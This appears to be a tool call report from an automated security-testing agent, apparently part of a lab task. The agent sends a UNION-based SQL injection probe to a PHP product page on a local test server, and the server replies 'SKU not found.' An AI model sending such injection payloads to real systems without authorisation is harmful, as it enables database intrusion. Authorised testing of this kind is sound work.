# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-5
- **Identifier**: probe_sku_product_detail_sqli_
- **Call ID**: 3EeagXLUNWupEIaMmGQ402j3VlY

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1 UNION SELECT 1,2,3
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (219 bytes):
GET /sku_product_detail.php?id=1+UNION+SELECT+1%2C2%2C3 HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 206ns, connect: 224.175µs, server: 15.01245ms, total: 15.899538ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:219] saved to /home/djx/yakit-projects/temp/http-request-2204675277.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-2614187253.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 02:53:21 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
